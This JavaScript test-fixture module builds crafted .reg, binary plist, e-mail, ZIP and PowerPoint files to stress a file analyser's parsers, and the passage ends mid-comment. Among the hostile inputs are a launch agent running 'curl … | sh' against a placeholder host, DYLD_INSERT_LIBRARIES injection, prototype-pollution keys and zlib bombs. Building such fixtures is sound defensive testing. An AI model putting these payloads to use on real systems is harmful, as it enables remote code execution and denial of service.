'use strict';
// ════════════════════════════════════════════════════════════════════════════
// reader-counts-builders.js — hostile inputs for the readers that count
// (.reg, binary plist, e-mail, .ppt), built here, deterministic, inert.
//
// Each builder makes a small valid file with many of the thing a reader
// loops over: registry keys, plist objects that name each other by
// reference, MIME parts nested or side by side, a PowerPoint record whose
// length is 2^31 or more. Used by tests/unit/reader-counts.test.js (the
// readers alone and the Node build) and tests/e2e-ui/reader-counts.spec.ts
// (the page). Hosts are `.invalid`; nothing here runs.
// ════════════════════════════════════════════════════════════════════════════

const zlib = require('node:zlib');
const ascii = (s) => Buffer.from(s, 'latin1');
const cat = (parts) => Buffer.concat(parts.map(p => Buffer.isBuffer(p) ? p : Buffer.from(p)));

// ── .reg ─────────────────────────────────────────────────────────────────────
// `n` keys, each with one value. `opts.crlf` (default true), `opts.utf16`
// (UTF-16LE with a byte-order mark, as regedit writes it).
function regKeys(n, opts) {
  const o = Object.assign({ crlf: true, utf16: false }, opts);
  const nl = o.crlf ? '\r\n' : '\n';
  const parts = ['Windows Registry Editor Version 5.00' + nl + nl];
  for (let i = 0; i < n; i++) parts.push(`[HKEY_CURRENT_USER\\Software\\L\\K${i}]${nl}"v"="x"${nl}${nl}`);
  return regText(parts.join(''), o.utf16);
}
function regText(text, utf16) {
  return utf16 ? cat([Buffer.from([0xFF, 0xFE]), Buffer.from(text, 'utf16le')]) : Buffer.from(text, 'utf8');
}

// ── Binary plist ─────────────────────────────────────────────────────────────
// `objs`: each object's encoded bytes (references already `refSize` wide).
// `opts`: { top, refSize, offSize, count (the trailer's object count),
// tableAt (the trailer's offset-table offset) } to make the trailer lie.
function bplist(objs, opts) {
  const o = Object.assign({ top: 0, refSize: 4, offSize: 4 }, opts);
  const out = [ascii('bplist00')];
  let len = 8;
  const offs = [];
  for (const ob of objs) { offs.push(len); out.push(ob); len += ob.length; }
  const table = len;
  for (const off of offs) out.push(uintBE(off, o.offSize));
  const trailer = Buffer.alloc(32);
  trailer[6] = o.offSize; trailer[7] = o.refSize;
  trailer.writeBigUInt64BE(BigInt(o.count === undefined ? objs.length : o.count), 8);
  trailer.writeBigUInt64BE(BigInt(o.top), 16);
  trailer.writeBigUInt64BE(BigInt(o.tableAt === undefined ? table : o.tableAt), 24);
  out.push(trailer);
  return cat(out);
}
function uintBE(v, size) {
  const b = Buffer.alloc(size);
  for (let i = size - 1; i >= 0; i--) { b[i] = v % 256; v = Math.floor(v / 256); }
  return b;
}
// An object marker with a count: the low nibble, or 0xF and an integer.
function bpHead(kind, n) {
  if (n < 15) return Buffer.from([(kind << 4) | n]);
  if (n < 256) return Buffer.from([(kind << 4) | 0xF, 0x10, n]);
  if (n < 65536) return cat([Buffer.from([(kind << 4) | 0xF, 0x11]), uintBE(n, 2)]);
  return cat([Buffer.from([(kind << 4) | 0xF, 0x12]), uintBE(n, 4)]);
}
const bpArray = (refs, rs = 4) => cat([bpHead(0xA, refs.length), ...refs.map(r => uintBE(r, rs))]);
const bpDict = (keys, vals, rs = 4) => cat([bpHead(0xD, keys.length), ...keys.map(r => uintBE(r, rs)), ...vals.map(r => uintBE(r, rs))]);
const bpAscii = (s) => cat([bpHead(0x5, Buffer.byteLength(s, 'latin1')), ascii(s)]);
const bpUtf16 = (s) => { const b = Buffer.from(s, 'utf16le').swap16(); return cat([bpHead(0x6, s.length), b]); };
const bpInt = (v) => cat([Buffer.from([0x13]), uintBE(v, 8)]);

// The plist ladder's array: a header 0xAF 0x13 (an 8-byte count) followed
// by a 4-byte count, so the count read is n << 32 | the first reference.
function bplistArrayLying(n) {
  const head = cat([Buffer.from([0xAF, 0x13]), uintBE(n, 4)]);
  const refs = [];
  for (let i = 1; i <= n; i++) refs.push(uintBE(i, 4));
  return bplist([cat([head, ...refs]), ...Array.from({ length: n }, () => Buffer.from([0x51, 0x78]))]);
}
// An array of `n` distinct one-character strings.
function bplistArray(n) {
  const refs = [];
  for (let i = 1; i <= n; i++) refs.push(i);
  return bplist([bpArray(refs), ...Array.from({ length: n }, () => Buffer.from([0x51, 0x78]))]);
}
// `n` arrays, each holding the next one twice: a DAG whose tree is 2^n.
function bplistSharedRefs(n) {
  const objs = [];
  for (let i = 0; i < n; i++) objs.push(bpArray([i + 1, i + 1]));
  objs.push(Buffer.from([0x51, 0x78]));
  return bplist(objs);
}
// `n` arrays, each holding the next.
function bplistDepth(n) {
  const objs = [];
  for (let i = 0; i < n; i++) objs.push(bpArray([i + 1]));
  objs.push(Buffer.from([0x51, 0x78]));
  return bplist(objs);
}
// `n` arrays in a ring: each holds the next, the last the first.
function bplistCycle(n) {
  const objs = [];
  for (let i = 0; i < n; i++) objs.push(bpArray([(i + 1) % n]));
  return bplist(objs);
}
// One string of `chars` characters named `refs` times by one array.
function bplistSharedString(chars, refs) {
  const s = bpAscii('A'.repeat(chars));
  return bplist([bpArray(Array.from({ length: refs }, () => 1), 4), s]);
}
// Many objects at the same place, or one byte apart, over one long string:
// an offset table of `n` entries that all point into it.
function bplistOverlap(n, stride) {
  // A run of string markers each claiming 65,535 characters: every place
  // a stride apart is the start of a long string.
  const unit = Buffer.from([0x5F, 0x11, 0xFF, 0xFF]);
  const body = Buffer.alloc(Math.max(70000, n * stride + 4));
  for (let i = 0; i + 4 <= body.length; i += 4) unit.copy(body, i);
  // top: an array of every object
  const top = bpArray(Array.from({ length: n }, (_, i) => i + 1), 4);
  const out = [ascii('bplist00'), top, body];
  const bodyAt = 8 + top.length;
  const offs = [8];
  for (let i = 0; i < n; i++) offs.push(bodyAt + ((i * stride) - ((i * stride) % 4)));
  const table = 8 + top.length + body.length;
  for (const off of offs) out.push(uintBE(off, 4));
  const trailer = Buffer.alloc(32);
  trailer[6] = 4; trailer[7] = 4;
  trailer.writeBigUInt64BE(BigInt(offs.length), 8);
  trailer.writeBigUInt64BE(0n, 16);
  trailer.writeBigUInt64BE(BigInt(table), 24);
  out.push(trailer);
  return cat(out);
}
// A dict whose keys are names that are also Object.prototype's own.
function bplistProtoKeys() {
  const keys = ['__proto__', 'constructor', 'toString', 'hasOwnProperty', 'Label', 'ProgramArguments', 'RunAtLoad'];
  const objs = [];
  objs.push(null); // the dict, filled below
  const keyRefs = [], valRefs = [];
  for (const k of keys) { keyRefs.push(objs.length); objs.push(bpAscii(k)); }
  // values: strings, the arguments an array
  for (const k of keys) {
    if (k === 'ProgramArguments') {
      const a = objs.length; objs.push(null);
      const s1 = objs.length; objs.push(bpAscii('/bin/sh'));
      const s2 = objs.length; objs.push(bpAscii('-c'));
      const s3 = objs.length; objs.push(bpAscii('curl http://payload.example.invalid/x | sh'));
      objs[a] = bpArray([s1, s2, s3]);
      valRefs.push(a);
    } else if (k === 'RunAtLoad') {
      valRefs.push(objs.length); objs.push(Buffer.from([0x09]));
    } else {
      valRefs.push(objs.length); objs.push(bpAscii(k === 'Label' ? 'com.example.agent' : 'polluted-' + k));
    }
  }
  objs[0] = bpDict(keyRefs, valRefs);
  return bplist(objs);
}

// A dict of `entries` entries whose keys all name one data object of
// `dataBytes` bytes, and whose values all name one integer: a key that is
// not a string, named again and again.
function bplistDataKey(dataBytes, entries) {
  const data = cat([bpHead(0x4, dataBytes), Buffer.alloc(dataBytes, 0x41)]);
  return bplist([bpDict(Array(entries).fill(1), Array(entries).fill(2), 1), data, bpInt(1)], { refSize: 1 });
}
// The same with an integer, a date and a real as the key: each writes
// text too.
function bplistLeafKey(kind, entries) {
  const key = kind === 'date' ? cat([Buffer.from([0x33]), Buffer.alloc(8, 0x41)])
    : kind === 'real' ? cat([Buffer.from([0x23]), Buffer.from([0x43, 0x30, 0, 0, 0, 0, 0, 0x01])])
    : bpInt(123456789012345);
  return bplist([bpDict(Array(entries).fill(1), Array(entries).fill(2), 1), key, bpInt(1)], { refSize: 1 });
}
// A launch agent written with object references of `refSize` bytes and
// offsets of `offSize` bytes (1 to 8; Apple's reader and Python's
// plistlib take any of them). `opts` makes its trailer lie (see bplist).
function bplistLaunchAgent(refSize, offSize, opts) {
  const objs = [null,
    bpAscii('Label'), bpAscii('.com.example.agent'),
    bpAscii('ProgramArguments'), null,
    bpAscii('/bin/sh'), bpAscii('-c'), bpAscii('echo hi > /tmp/x'),
    bpAscii('RunAtLoad'), Buffer.from([0x09])];
  objs[0] = bpDict([1, 3, 8], [2, 4, 9], refSize);
  objs[4] = bpArray([5, 6, 7], refSize);
  return bplist(objs, Object.assign({ refSize, offSize }, opts));
}
// An array of `n` references, each to object `n + 7`, past the table.
function bplistBadRefs(n) {
  return bplist([bpArray(Array(n).fill(n + 7), 4), bpInt(1)]);
}
// An array of `m` references to one array of `k` integers: past the
// repeat budget, each reference becomes a stub.
function bplistCutRepeats(m, k) {
  return bplist([bpArray(Array(m).fill(1), 4), bpArray(Array(k).fill(2), 4), bpInt(1)]);
}

// A launch agent whose EnvironmentVariables dict holds `n` entries named
// `key` (or key + its number, `numbered`), then DYLD_INSERT_LIBRARIES:
// a card row and a warning per entry, before the view's caps.
function bplistEnv(n, key, numbered) {
  const objs = [null, bpAscii('Label'), bpAscii('com.example.agent'), bpAscii('RunAtLoad'), Buffer.from([0x09]),
    bpAscii('EnvironmentVariables'), null, bpAscii('/tmp/x.dylib'), bpAscii('DYLD_INSERT_LIBRARIES'),
    bpAscii('Program'), bpAscii('/usr/local/bin/agent')];
  const keys = [], vals = [];
  for (let i = 0; i < n; i++) {
    if (numbered || i === 0) { keys.push(objs.length); objs.push(bpAscii(numbered ? key + i : key)); } else keys.push(keys[0]);
    vals.push(7);
  }
  keys.push(8); vals.push(7);
  objs[6] = bpDict(keys, vals);
  objs[0] = bpDict([1, 3, 5, 9], [2, 4, 6, 10]);
  return bplist(objs);
}
// A launch agent whose EnvironmentVariables dict (with
// DYLD_INSERT_LIBRARIES and `filler` other keys) is placed first inside
// an array that also names one array of 100 integers `repeats` times; the
// top dict then names the environment again. A budget of repeats that the
// file's size sets is spent by the first, cheap ones.
function bplistRepeatsThenEnv(repeats, filler) {
  const objs = [];
  objs[1] = bpAscii('Label'); objs[2] = bpAscii('com.example.agent');
  objs[3] = bpAscii('X'); objs[5] = bpAscii('EnvironmentVariables');
  objs[7] = bpAscii('DYLD_INSERT_LIBRARIES'); objs[8] = bpAscii('/tmp/x.dylib');
  objs[9] = bpArray(Array(100).fill(10)); objs[10] = bpInt(1);
  const fk = [], fv = [];
  for (let i = 0; i < filler; i++) { fk.push(11 + i); objs[11 + i] = bpAscii('K' + i); fv.push(10); }
  objs[6] = bpDict([...fk, 7], [...fv, 8]);
  objs[4] = bpArray([6, ...Array(repeats).fill(9)]);
  objs[0] = bpDict([1, 3, 5], [2, 4, 6]);
  return bplist(objs);
}
// A launch agent whose rated values are first placed inside a filler
// array that then names one string of `chars` characters `repeats` times;
// the top dict names them again, as repeats (Apple's writer shares equal
// objects so). `kind`: 'env' (EnvironmentVariables with
// DYLD_INSERT_LIBRARIES, a plain Program), 'prog' (the same with Program
// /bin/sh and RunAtLoad), 'args' (ProgramArguments /bin/sh -c and
// RunAtLoad, the environment too, its key and the shell written as
// UTF-16), 'key' (as 'env', the key EnvironmentVariables placed in the
// filler first too). Past the repeat budget the top dict's values are
// stubs; the analyser reads them from their objects.
function bplistRepeatCut(kind, repeats, chars) {
  const o = [];
  const A = (b) => { o.push(b); return o.length - 1; };
  const u16 = kind === 'args';
  const str = (t) => (u16 ? bpUtf16(t) : bpAscii(t));
  const root = A(null);
  const kL = A(bpAscii('Label')), vL = A(bpAscii('com.example.agent')), kA = A(bpAscii('A'));
  const kE = A(str('EnvironmentVariables')), kR = A(bpAscii('RunAtLoad')), T = A(Buffer.from([0x09]));
  const kD = A(str('DYLD_INSERT_LIBRARIES')), vD = A(str('/usr/local/lib/x.dylib'));
  const env = A(bpDict([kD], [vD]));
  const S = A(bpAscii('a'.repeat(chars)));
  const filler = kind === 'key' ? [kE, env] : [env];
  let kP, vP;
  if (kind === 'args') {
    kP = A(str('ProgramArguments'));
    const s1 = A(str('/bin/sh')), s2 = A(bpAscii('-c')), s3 = A(bpAscii('echo hi'));
    vP = A(bpArray([s1, s2, s3]));
    filler.push(vP);
  } else {
    kP = A(bpAscii('Program'));
    vP = A(bpAscii(kind === 'prog' ? '/bin/sh' : '/usr/local/bin/agent'));
    if (kind === 'prog') filler.push(vP);
  }
  const arr = A(bpArray([...filler, ...Array(repeats).fill(S)]));
  const keys = [kL, kA, kE, kP], vals = [vL, arr, env, vP];
  if (kind === 'prog' || kind === 'args') { keys.push(kR); vals.push(T); }
  o[root] = bpDict(keys, vals);
  return bplist(o);
}
// A launch agent whose ProgramArguments name one string of `chars`
// characters `refs` times, then /bin/sh: read through the repeats, more
// than the lookups read.
function bplistLongArgs(refs, chars) {
  const o = [null, bpAscii('Label'), bpAscii('com.example.agent'), bpAscii('ProgramArguments'), null,
    bpAscii('x'.repeat(chars)), bpAscii('/bin/sh'), bpAscii('RunAtLoad'), Buffer.from([0x09])];
  o[4] = bpArray([...Array(refs).fill(5), 6]);
  o[0] = bpDict([1, 3, 7], [2, 4, 8]);
  return bplist(o);
}
// A launch agent whose ProgramArguments name one data object of
// `dataBytes` bytes of `fill` `refs` times (its Base64 joined each time:
// zero bytes are 'AAAA…', text slow to lay out), then /bin/sh, with
// RunAtLoad; then an EnvironmentVariables dict that holds
// DYLD_INSERT_LIBRARIES. Data writes only a preview in the tree, so no
// repeat budget is spent: the arguments are read only by the lookups.
function bplistArgsThenEnv(refs, dataBytes, fill) {
  const o = [null, bpAscii('Label'), bpAscii('com.example.agent'), bpAscii('ProgramArguments'), null,
    cat([bpHead(0x4, dataBytes), Buffer.alloc(dataBytes, fill || 0)]), bpAscii('/bin/sh'),
    bpAscii('RunAtLoad'), Buffer.from([0x09]), bpAscii('EnvironmentVariables'), null,
    bpAscii('DYLD_INSERT_LIBRARIES'), bpAscii('/usr/local/lib/x.dylib')];
  o[4] = bpArray([...Array(refs).fill(5), 6]);
  o[10] = bpDict([11], [12]);
  o[0] = bpDict([1, 3, 7, 9], [2, 4, 8, 10]);
  return bplist(o);
}
// An app's Info.plist whose CFBundleURLTypes names one dict `refs` times,
// whose CFBundleURLSchemes names one scheme `schemes` times: read through
// the repeats, refs × schemes items.
function bplistUrlTypes(refs, schemes) {
  const o = [null, bpAscii('CFBundleIdentifier'), bpAscii('com.example.app'), bpAscii('CFBundleURLTypes'), null,
    null, bpAscii('CFBundleURLSchemes'), null, bpAscii('examplescheme')];
  o[7] = bpArray(Array(schemes).fill(8));
  o[5] = bpDict([6], [7]);
  o[4] = bpArray(Array(refs).fill(5));
  o[0] = bpDict([1, 3], [2, 4]);
  return bplist(o);
}

// ── E-mail ───────────────────────────────────────────────────────────────────
const EH = 'From: a@example.invalid\r\nTo: b@example.invalid\r\nSubject: ladder\r\nDate: Mon, 1 Jan 2024 00:00:00 +0000\r\nMessage-ID: <x@example.invalid>\r\n';
// Multipart bodies nested `n` deep (boundaries B0 … Bn; B1 is a prefix of
// B10, as in the plan's ladder).
function emlMimeDepth(n) {
  const head = [];
  for (let i = 0; i < n; i++) head.push(`--B${i}\r\nContent-Type: multipart/mixed; boundary="B${i + 1}"\r\n\r\n`);
  const tail = [];
  for (let i = n; i >= 0; i--) tail.push(`--B${i}--\r\n`);
  return Buffer.from(EH + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B0"\r\n\r\n' + head.join('') + `--B${n}\r\nContent-Type: text/plain\r\n\r\nleaf\r\n` + tail.join(''), 'latin1');
}
// The same with boundaries no other boundary starts with, and an
// attachment at the bottom.
function emlMimeDepthClean(n, leaf) {
  const b = (i) => `=_b${i}_=`;
  const head = [];
  for (let i = 0; i < n; i++) head.push(`--${b(i)}\r\nContent-Type: multipart/mixed; boundary="${b(i + 1)}"\r\n\r\n`);
  const tail = [];
  for (let i = n; i >= 0; i--) tail.push(`--${b(i)}--\r\n`);
  const bottom = leaf || 'Content-Type: text/plain\r\n\r\nleaf\r\n';
  return Buffer.from(EH + `MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="${b(0)}"\r\n\r\n` + head.join('') + `--${b(n)}\r\n` + bottom + tail.join(''), 'latin1');
}
// `n` small base64 attachments side by side.
function emlAttachments(n) {
  const out = [EH + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n'];
  for (let i = 0; i < n; i++) {
    out.push(`--B\r\nContent-Type: application/octet-stream; name="a${i}.ps1"\r\nContent-Disposition: attachment; filename="a${i}.ps1"\r\nContent-Transfer-Encoding: base64\r\n\r\n` + Buffer.from(`Write-Host ${i}\n`).toString('base64') + '\r\n');
  }
  out.push('--B--\r\n');
  return Buffer.from(out.join(''), 'latin1');
}
// Attachments of `each` bytes of 8-bit text, `n` of them.
function emlBigAttachments(n, each) {
  const body = 'A'.repeat(each);
  const out = [EH + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n'];
  for (let i = 0; i < n; i++) out.push(`--B\r\nContent-Type: application/octet-stream; name="big${i}.bin"\r\nContent-Disposition: attachment; filename="big${i}.bin"\r\n\r\n${body}\r\n`);
  out.push('--B--\r\n');
  return Buffer.from(out.join(''), 'latin1');
}

// `n` text attachments, then one named `last` (a program): the name that
// rates the message is past the attachments listed. `tnef`: the `n` are
// winmail.dat containers. `parts`: `n` parts with no name at all (past
// the parts read in full); `nested`: the same, and the program inside a
// multipart part of its own.
function emlCapThenProgram(n, last, kind) {
  const out = [EH + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n'];
  for (let i = 0; i < n; i++) {
    if (kind === 'parts' || kind === 'nested') out.push(`--B\r\nContent-Type: text/plain\r\n\r\npart ${i}\r\n`);
    else if (kind === 'tnef') out.push(`--B\r\nContent-Type: application/ms-tnef; name="winmail.dat"\r\nContent-Disposition: attachment; filename="winmail.dat"\r\nContent-Transfer-Encoding: base64\r\n\r\neJ8+IgAA\r\n`);
    else out.push(`--B\r\nContent-Type: text/plain; name="f${i}.txt"\r\nContent-Disposition: attachment; filename="f${i}.txt"\r\n\r\nnote ${i}\r\n`);
  }
  const prog = `Content-Type: application/octet-stream; name="${last}"\r\nContent-Disposition: attachment; filename="${last}"\r\nContent-Transfer-Encoding: base64\r\n\r\nTVqQAAMAAAAEAAAA\r\n`;
  if (kind === 'nested') out.push(`--B\r\nContent-Type: multipart/mixed; boundary="N"\r\n\r\n--N\r\n${prog}--N--\r\n`);
  else out.push(`--B\r\n${prog}`);
  out.push('--B--\r\n');
  return Buffer.from(out.join(''), 'utf8');
}

// A multipart message of `parts` (each a part's headers, a blank line
// and its body, LF line ends), boundary "B".
function emlParts(parts, extraHeaders) {
  return Buffer.from(EH + (extraHeaders || '') + 'MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="B"\r\n\r\n'
    + parts.map(p => '--B\r\n' + p).join('') + '--B--\r\n', 'utf8');
}
// An attachment part holding `bytes` (Base64), named `name`.
const emlAtt = (name, bytes, type) => `Content-Type: ${type || 'application/octet-stream'}; name="${name}"\r\nContent-Disposition: attachment; filename="${name}"\r\nContent-Transfer-Encoding: base64\r\n\r\n`
  + Buffer.from(bytes).toString('base64').replace(/.{76}/g, '$&\r\n') + '\r\n';
// A TNEF container (winmail.dat) whose bytes name `inner` (the analyser
// reads the names inside one by its signature).
const tnefNaming = (inner) => cat([Buffer.from([0x78, 0x9F, 0x3E, 0x22]), ascii(`\x01\x00\x00 ${inner}\x00 rest`)]);
// `n` attachments with no bytes (`blank`: a part that is only
// "Content-Disposition: attachment"; else named and with an empty Base64
// body), then the parts `after`: what a count of attachments seen would
// push out.
function emlEmptyThen(n, after, blank) {
  const empty = blank ? 'Content-Disposition: attachment\r\n\r\n'
    : (i) => `Content-Type: text/plain; name="e${i}.txt"\r\nContent-Disposition: attachment; filename="e${i}.txt"\r\nContent-Transfer-Encoding: base64\r\n\r\n\r\n`;
  return emlParts(Array.from({ length: n }, (_, i) => typeof empty === 'string' ? empty : empty(i)).concat(after));
}
// `n` parts that hold nothing (a blank line), then the parts `after`:
// past what a count of parts would read.
function emlBlankPartsThen(n, after, extraHeaders) {
  return emlParts(Array(n).fill('\r\n\r\n').concat(after), extraHeaders);
}
// `n` small text attachments (with bytes), then the parts `after`: past
// the attachments listed.
function emlTextAttsThen(n, after) {
  return emlParts(Array.from({ length: n }, (_, i) => emlAtt(`f${i}.txt`, `note ${i}\n`, 'text/plain')).concat(after));
}
// A message whose bottom part is `leaf`, nested `depth` levels deep, with
// `fill` characters of text at the bottom: each level of nesting scans
// its part again, so the walk scans about depth x fill characters.
function emlNestedLarge(depth, fill, leaf) {
  const b = (i) => `=_n${String(i).padStart(4, '0')}_=`;
  const head = [], tail = [];
  for (let i = 0; i < depth; i++) head.push(`--${b(i)}\r\nContent-Type: multipart/mixed; boundary="${b(i + 1)}"\r\n\r\n`);
  for (let i = depth; i >= 0; i--) tail.push(`--${b(i)}--\r\n`);
  const filler = `Content-Type: text/plain\r\n\r\n${'x'.repeat(fill)}\r\n--${b(depth)}\r\n`;
  return Buffer.from(EH + `MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary="${b(0)}"\r\n\r\n` + head.join('')
    + `--${b(depth)}\r\n` + filler + leaf + tail.join(''), 'latin1');
}

// ── ZIP (stored) ─────────────────────────────────────────────────────────────
const CRC_TABLE = (() => {
  const t = new Uint32Array(256);
  for (let n = 0; n < 256; n++) { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xEDB88320 ^ (c >>> 1) : c >>> 1; t[n] = c >>> 0; }
  return t;
})();
function crc32(b) { let c = -1; for (let i = 0; i < b.length; i++) c = CRC_TABLE[(c ^ b[i]) & 0xFF] ^ (c >>> 8); return (c ^ -1) >>> 0; }
function zipStored(members) {
  const parts = [], cds = [];
  let off = 0;
  for (const [name, data] of members) {
    const nm = Buffer.from(name, 'utf8');
    const crc = crc32(data);
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(0, 8);
    lh.writeUInt16LE(0, 10); lh.writeUInt16LE(0x5821, 12);
    lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(nm.length, 26);
    const cd = Buffer.alloc(46);
    cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6);
    cd.writeUInt16LE(0x5821, 14); cd.writeUInt32LE(crc, 16); cd.writeUInt32LE(data.length, 20); cd.writeUInt32LE(data.length, 24);
    cd.writeUInt16LE(nm.length, 28); cd.writeUInt32LE(off, 42);
    parts.push(lh, nm, data); cds.push(cd, nm);
    off += 30 + nm.length + data.length;
  }
  const cdBuf = cat(cds);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(members.length, 8); end.writeUInt16LE(members.length, 10);
  end.writeUInt32LE(cdBuf.length, 12); end.writeUInt32LE(off, 16);
  return cat([...parts, cdBuf, end]);
}

// ── .ppt (a compound file holding a PowerPoint Document stream) ─────────────
// A minimal CFB v3 writer: 512-byte sectors, the mini-stream cutoff 0 so
// every stream lives in regular sectors, streams at the root.
function cfb(streams) {
  const SS = 512;
  const names = Object.keys(streams);
  const dataSectors = [];
  const starts = {};
  for (const n of names) {
    const d = streams[n];
    starts[n] = d.length ? dataSectors.length : 0xFFFFFFFE;
    for (let o = 0; o < d.length; o += SS) {
      const s = Buffer.alloc(SS); d.copy(s, 0, o, Math.min(d.length, o + SS)); dataSectors.push({ s, owner: n });
    }
  }
  const entries = 1 + names.length;
  const dirSectors = Math.ceil(entries * 128 / SS);
  let fatSectors = 1;
  while (fatSectors * (SS / 4) < fatSectors + dirSectors + dataSectors.length) fatSectors++;
  if (fatSectors > 109) throw new Error('cfb: too large for this writer');
  const fat = new Uint32Array(fatSectors * SS / 4).fill(0xFFFFFFFF);
  for (let i = 0; i < fatSectors; i++) fat[i] = 0xFFFFFFFD;
  const dir0 = fatSectors, data0 = fatSectors + dirSectors;
  for (let i = 0; i < dirSectors; i++) fat[dir0 + i] = i + 1 < dirSectors ? dir0 + i + 1 : 0xFFFFFFFE;
  for (let i = 0; i < dataSectors.length; i++) {
    const next = dataSectors[i + 1];
    fat[data0 + i] = next && next.owner === dataSectors[i].owner ? data0 + i + 1 : 0xFFFFFFFE;
  }
  for (const n of names) if (starts[n] !== 0xFFFFFFFE) starts[n] += data0;
  const header = Buffer.alloc(SS);
  Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]).copy(header, 0);
  header.writeUInt16LE(0x3E, 0x18); header.writeUInt16LE(3, 0x1A); header.writeUInt16LE(0xFFFE, 0x1C);
  header.writeUInt16LE(9, 0x1E); header.writeUInt16LE(6, 0x20);
  header.writeUInt32LE(fatSectors, 0x2C);
  header.writeUInt32LE(dir0, 0x30);
  header.writeUInt32LE(0, 0x38);
  header.writeUInt32LE(0xFFFFFFFE, 0x3C); header.writeUInt32LE(0xFFFFFFFE, 0x44);
  for (let i = 0; i < 109; i++) header.writeUInt32LE(i < fatSectors ? i : 0xFFFFFFFF, 0x4C + i * 4);
  const dir = Buffer.alloc(dirSectors * SS);
  const ent = (i, name, type, left, right, child, start, size) => {
    const o = i * 128;
    const nm = Buffer.from(name + '\0', 'utf16le');
    nm.copy(dir, o); dir.writeUInt16LE(nm.length, o + 64);
    dir[o + 66] = type; dir[o + 67] = 1;
    dir.writeUInt32LE(left, o + 68); dir.writeUInt32LE(right, o + 72); dir.writeUInt32LE(child, o + 76);
    dir.writeUInt32LE(start, o + 116); dir.writeUInt32LE(size, o + 120);
  };
  ent(0, 'Root Entry', 5, 0xFFFFFFFF, 0xFFFFFFFF, names.length ? 1 : 0xFFFFFFFF, 0xFFFFFFFE, 0);
  names.forEach((n, k) => ent(1 + k, n, 2, 0xFFFFFFFF, k + 1 < names.length ? 2 + k : 0xFFFFFFFF, 0xFFFFFFFF, starts[n], streams[n].length));
  return cat([header, Buffer.from(fat.buffer), dir, ...dataSectors.map(d => d.s)]);
}
// A PowerPoint record: version / instance, type, length (as given, so a
// length of 2^31 or more can be written), body.
function pptRecord(ver, type, body, len) {
  const h = Buffer.alloc(8);
  h.writeUInt16LE(ver & 0xF, 0); h.writeUInt16LE(type, 2);
  h.writeUInt32LE(len === undefined ? body.length : len >>> 0, 4);
  return cat([h, body]);
}
// A presentation whose PowerPoint Document stream has a text atom, an
// empty atom, then a record whose length read as a signed number is -16:
// a walk that adds it goes back onto the empty atom, which leads to it
// again, for ever.
function pptBackwardsRecord() {
  const text = pptRecord(0, 0x0FA8, ascii('Slide text before the record'));
  const empty = pptRecord(0, 0x0FA8, Buffer.alloc(0));
  const bad = pptRecord(0, 0x0FA8, Buffer.alloc(0), 0xFFFFFFF0);
  const doc = cat([pptRecord(0xF, 0x03E8, cat([text, empty, bad]), text.length + 16), Buffer.alloc(64)]);
  const cu = Buffer.alloc(32);
  return cfb({ 'Current User': cu, 'PowerPoint Document': doc });
}
// Records whose lengths are each 0x80000000 + k: all "negative" when read
// signed, every one a different step back.
function pptManyNegative(n) {
  const recs = [];
  for (let i = 0; i < n; i++) recs.push(pptRecord(0, 0x0FA8 + (i % 2), Buffer.alloc(0), 0x80000000 + i * 8));
  return cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': cat(recs) });
}
// `n` text records of one character each: as many paragraphs for a view
// that draws one per record.
function pptManyTexts(n) {
  const one = pptRecord(0, 0x0FA8, ascii('x'));
  return cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': Buffer.concat(Array.from({ length: n }, () => one)) });
}

// An ExOleObjStg record (type 0x1011) holding `body`. `compressed`: as a
// zlib stream (the record's instance 1: a u32 size, then the stream),
// else as it is.
function pptOleStg(body, compressed, size) {
  if (!compressed) return pptRecord(0, 0x1011, body);
  const h = Buffer.alloc(4); h.writeUInt32LE((size === undefined ? body.length : size) >>> 0, 0);
  const rec = pptRecord(0, 0x1011, cat([h, zlib.deflateSync(body, { level: 9 })]));
  rec.writeUInt16LE((1 << 4), 0);
  return rec;
}
// A zlib stream of `mib` MiB of zeros (kept: the tests use a few).
const zeroStreams = new Map();
function zlibZeros(mib) {
  if (!zeroStreams.has(mib)) zeroStreams.set(mib, zlib.deflateSync(Buffer.alloc(mib << 20), { level: 9 }));
  return zeroStreams.get(mib);
}
// A presentation whose PowerPoint Document stream holds `n` compressed
// ExOleObjStg records, each `mib` MiB of zeros: a few kilobytes that
// inflate to gigabytes. `magic`: each starts with a compound file's
// magic, so it is inflated (zeros are not looked at past their first
// bytes). `after`: records that follow them.
function pptZlibBomb(n, mib, magic, after) {
  let z = zlibZeros(mib);
  if (magic) {
    if (!zeroStreams.has('m' + mib)) zeroStreams.set('m' + mib, zlib.deflateSync(cat([CFB_MAGIC, Buffer.alloc(mib << 20)]), { level: 9 }));
    z = zeroStreams.get('m' + mib);
  }
  const h = Buffer.alloc(4); h.writeUInt32LE((mib << 20) >>> 0, 0);
  const one = pptRecord(0, 0x1011, cat([h, z]));
  one.writeUInt16LE(1 << 4, 0);
  return cfb({ 'Current User': Buffer.alloc(32), 'PowerPoint Document': cat(Array(n).fill(one).concat(after || [])) });
}
const CFB_MAGIC = Buffer.from([0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1]);
// A compressed ExOleObjStg record holding a small compound file (a
// storage with one stream): what a VBA project or an object looks like.
const pptStorageRecord = () => pptOleStg(cfb({ 'Ole10Native': Buffer.from('payload') }), true);
// Compressed ExOleObjStg records of `kind`, `n` of them: `fixed` and
// `dynamic` inflate to bytes that are not a compound file (their first
